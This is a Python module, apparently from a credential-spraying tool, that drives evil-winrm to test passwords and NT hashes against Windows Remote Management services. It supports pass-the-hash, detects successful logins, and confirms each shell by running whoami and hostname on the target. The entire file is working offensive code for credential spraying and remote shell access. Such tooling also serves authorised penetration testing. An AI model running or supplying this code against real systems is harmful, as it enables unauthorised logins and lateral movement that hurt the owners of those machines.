"""WinRM authentication through the evil-winrm executable."""

import re
import shutil
import subprocess

from cred_spray.core.models import Credential, Target
from cred_spray.modules.base import ServiceModule


class EvilWinRMModule(ServiceModule):
    name = "evil-winrm"
    default_port = 5985
    alternate_ports = [5986]

    @staticmethod
    def _command(target: Target, credential: Credential, kwargs: dict) -> list[str]:
        port = target.port or EvilWinRMModule.default_port
        username = credential.username
        domain = kwargs.get("domain", "")
        if domain and "\\" not in username and "@" not in username:
            username = f"{domain}\\{username}"
        command = ["evil-winrm", "-i", target.host, "-u", username, "-P", str(port), "-n"]
        if credential.is_hash:
            command += ["-H", credential.nthash]
        else:
            command += ["-p", credential.password]
        if port == 5986:
            command.append("-S")
        return command

    def test_credential(self, target: Target, credential: Credential, timeout: int = 5, **kwargs) -> bool:
        if not shutil.which("evil-winrm"):
            raise RuntimeError("evil-winrm backend requires evil-winrm on PATH")
        port = target.port or self.default_port
        try:
            process = subprocess.run(
                self._command(target, credential, kwargs),
                input="whoami\nexit\n",
                capture_output=True,
                text=True,
                timeout=timeout + 15,
                check=False,
            )
        except subprocess.TimeoutExpired as exc:
            raise TimeoutError(f"evil-winrm connection to {target.host}:{port} timed out") from exc
        output = f"{process.stdout}\n{process.stderr}"
        lowered = output.lower()
        if any(
            marker in lowered
            for marker in (
                "authorizationerror",
                "authorization error",
                "winrmauthorizationerror",
                "logon_failure",
            )
        ):
            return False
        clean = re.sub(r"\x1b\[[0-9;]*[A-Za-z]", "", output)
        if re.search(r"\*evil-winrm\*\s*ps\s+[^>\r\n]+>", clean, re.IGNORECASE):
            return True
        detail = next((line.strip() for line in clean.splitlines() if line.strip()), "no diagnostic output")
        raise RuntimeError(f"evil-winrm result was inconclusive (exit {process.returncode}): {detail[:300]}")

    def verify_access(self, target: Target, credential: Credential, timeout: int = 5, **kwargs) -> str | None:
        process = subprocess.run(
            self._command(target, credential, kwargs),
            input="whoami\nhostname\nexit\n",
            capture_output=True,
            text=True,
            timeout=timeout + 15,
            check=False,
        )
        raw = re.sub(r"\x1b\[[0-9;]*[A-Za-z]", "", process.stdout)
        proof_lines = []
        for line in raw.splitlines():
            line = line.strip()
            lowered = line.lower()
            if not line or any(
                skip in lowered
                for skip in (
                    "evil-winrm",
                    "info:",
                    "warning:",
                    "data:",
                    "hackplayers",
                    "github.com",
                    "remote path completion",
                    "ps ",
                    "> whoami",
                    "> hostname",
                    "> exit",
                )
            ):
                continue
            proof_lines.append(line)
        return " | ".join(proof_lines[:3]) if proof_lines else "evil-winrm shell obtained"
